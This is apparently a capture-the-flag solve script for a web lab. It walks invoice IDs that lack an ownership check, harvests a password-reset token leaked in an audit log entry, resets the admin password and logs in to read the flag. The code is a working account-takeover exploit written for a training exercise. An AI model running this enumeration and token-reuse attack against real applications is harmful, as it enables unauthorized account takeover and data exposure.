#!/usr/bin/env python3
"""Paper Trail: IDOR on invoices -> reset token leaked in an audit entry -> reset the admin -> /admin.
usage: python3 solve.py <instance-link>      (pip install requests)"""
import os, sys
sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "common"))
import random, re, time
import gate, instance


def main():
    if len(sys.argv) != 2:
        sys.exit(__doc__)
    base = instance.web_lab(sys.argv[1])
    print(f"[*] lab: {base}")
    s = gate.session(base)
    print("[+] proof-of-work gate passed")
    s.post(f"{base}/auth/register", data={"name": "pwn", "email": f"pwn{random.randint(10000, 99999)}@attacker.ctf",
                                          "password": "pwnpwnpwn"}, timeout=15).raise_for_status()
    print("[+] registered a throwaway account")

    token = account = None
    for i in range(40850, 40900):                  # invoice ids live around 408xx; no ownership check
        r = s.get(f"{base}/invoices/api/{i}", timeout=15)
        if r.status_code == 200:
            for ev in r.json().get("activity", []):
                m = re.search(r"reset_token=([0-9a-f]+)(?:\s+account=(\S+))?", ev.get("detail") or "")
                if m:
                    token, account = m.group(1), m.group(2) or "dana.whitfield@meridian-invoicing.ctf"
                    print(f"[+] invoice {i} ({r.json().get('client')}) leaks reset_token for {account}")
                    break
        if token:
            break
        time.sleep(0.2)                            # the lab rate-limits bursts
    if not token:
        sys.exit("[-] no leaked token (already used? press Reset lab)")

    s.post(f"{base}/auth/reset", data={"token": token, "newPassword": "pwned123!"}, timeout=15).raise_for_status()
    print("[+] admin password reset (token is not bound to who uses it)")

    s2 = gate.session(base)
    s2.post(f"{base}/auth/login", data={"email": account, "password": "pwned123!"}, timeout=15).raise_for_status()
    flag = instance.flag_in(s2.get(f"{base}/admin", timeout=15).text)
    sys.exit("[-] no flag on /admin") if not flag else print(f"[+] flag: {flag}")


if __name__ == "__main__":
    main()
